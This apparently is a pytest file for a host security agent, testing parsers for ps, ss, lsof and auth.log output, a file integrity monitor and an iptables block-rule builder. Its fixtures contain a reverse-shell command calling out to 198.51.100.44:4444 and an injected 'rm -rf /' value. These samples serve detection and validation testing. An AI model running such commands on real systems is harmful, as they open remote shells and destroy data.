"""Tests for Linux CLI output parsers (ps, ss, lsof, auth.log, iptables) and File Integrity Monitor."""

from __future__ import annotations

import os
from pathlib import Path
import pytest

from cesm.agent.fim import FileIntegrityMonitor, shannon_entropy
from cesm.agent.linux_tools import (
    build_iptables_block_command,
    parse_auth_log,
    parse_lsof_deleted_pids,
    parse_ps_output,
    parse_ss_output,
)


def test_parse_ps_and_lsof_deleted_binaries() -> None:
    raw_lsof = """
COMMAND   PID USER   FD   TYPE DEVICE SIZE/OFF   NODE NAME
implant  2499 www-data txt REG  8,1    40960 192831 /tmp/.x11/implant (deleted)
"""
    raw_ps = """
  812   101 www-data  1.2  2.0 nginx    nginx: worker process
 2401   812 www-data  4.5  1.1 bash     bash -i >& /dev/tcp/198.51.100.44/4444 0>&1
 2499  2401 www-data  2.1  0.9 implant  /tmp/.x11/implant
"""
    deleted = parse_lsof_deleted_pids(raw_lsof)
    assert deleted == {2499}

    procs = parse_ps_output(raw_ps, deleted_pids=deleted)
    assert len(procs) == 3
    by_pid = {p.pid: p for p in procs}
    assert by_pid[2401].parent_name == "nginx"
    assert by_pid[2499].parent_name == "bash"
    assert by_pid[2499].deleted_binary is True
    assert by_pid[812].deleted_binary is False


def test_parse_ss_output() -> None:
    raw_ss = """
Netid State  Recv-Q Send-Q Local Address:Port Peer Address:Port Process
tcp   LISTEN 0      128    0.0.0.0:22         0.0.0.0:*         users:(("sshd",pid=540,fd=3))
tcp   ESTAB  0      0      10.20.1.22:50444   198.51.100.44:4444 users:(("implant",pid=2499,fd=4))
udp   UNCONN 0      0      127.0.0.53:53      0.0.0.0:*         users:(("systemd-resolve",pid=410,fd=12))
"""
    sockets = parse_ss_output(raw_ss)
    assert len(sockets) == 3
    assert sockets[0].local_port == 22
    assert sockets[0].process_name == "sshd"
    assert sockets[1].remote_addr == "198.51.100.44"
    assert sockets[1].remote_port == 4444
    assert sockets[1].pid == 2499


def test_parse_auth_log() -> None:
    raw_auth = """
Dec 18 10:15:01 rhel-auth-01 sshd[9011]: Failed password for invalid user admin from 203.0.113.99 port 51001 ssh2
Dec 18 10:15:04 rhel-auth-01 sshd[9012]: Accepted publickey for secops from 10.10.0.5 port 49111 ssh2
Dec 18 10:15:08 rhel-auth-01 sudo: pam_unix(sudo:auth): authentication failure; logname= uid=1000 tty=/dev/pts/0 rhost=10.10.0.8 user=root
"""
    events = parse_auth_log(raw_auth)
    assert len(events) == 3
    assert events[0].outcome == "FAILURE"
    assert events[0].username == "admin"
    assert events[0].source_ip == "203.0.113.99"
    assert events[1].outcome == "SUCCESS"
    assert events[2].outcome == "FAILURE"
    assert events[2].username == "root"


def test_fim_baseline_modify_create_high_entropy_and_delete(tmp_path: Path) -> None:
    watch_dir = tmp_path / "watched"
    watch_dir.mkdir()
    cfg = watch_dir / "sshd_config"
    cfg.write_text("PermitRootLogin no\n", encoding="utf-8")

    fim = FileIntegrityMonitor([watch_dir], baseline_file=tmp_path / "baseline.json")
    baseline = fim.initialize_baseline()
    assert len(baseline) == 1
    assert baseline[0].event_type == "BASELINE"

    # Modify config + create random high-entropy encrypted file
    cfg.write_text("PermitRootLogin yes\n", encoding="utf-8")
    locked = watch_dir / "secrets.db.locked"
    locked.write_bytes(os.urandom(4096))

    changes = fim.scan_changes(update_baseline=True)
    by_type = {c.event_type: c for c in changes}
    assert "MODIFIED" in by_type
    assert "CREATED" in by_type
    assert by_type["CREATED"].entropy is not None and by_type["CREATED"].entropy > 7.4

    # Delete file
    locked.unlink()
    deleted_events = fim.scan_changes(update_baseline=True)
    assert any(ev.event_type == "DELETED" and ev.path.endswith("secrets.db.locked") for ev in deleted_events)
    assert shannon_entropy(b"aaaaaaaaaa") == 0.0


def test_iptables_command_validates_ip_strictly() -> None:
    cmd = build_iptables_block_command("203.0.113.99")
    assert cmd == ["iptables", "-I", "INPUT", "1", "-s", "203.0.113.99", "-j", "DROP"]

    with pytest.raises(ValueError):
        build_iptables_block_command("203.0.113.99; rm -rf /")
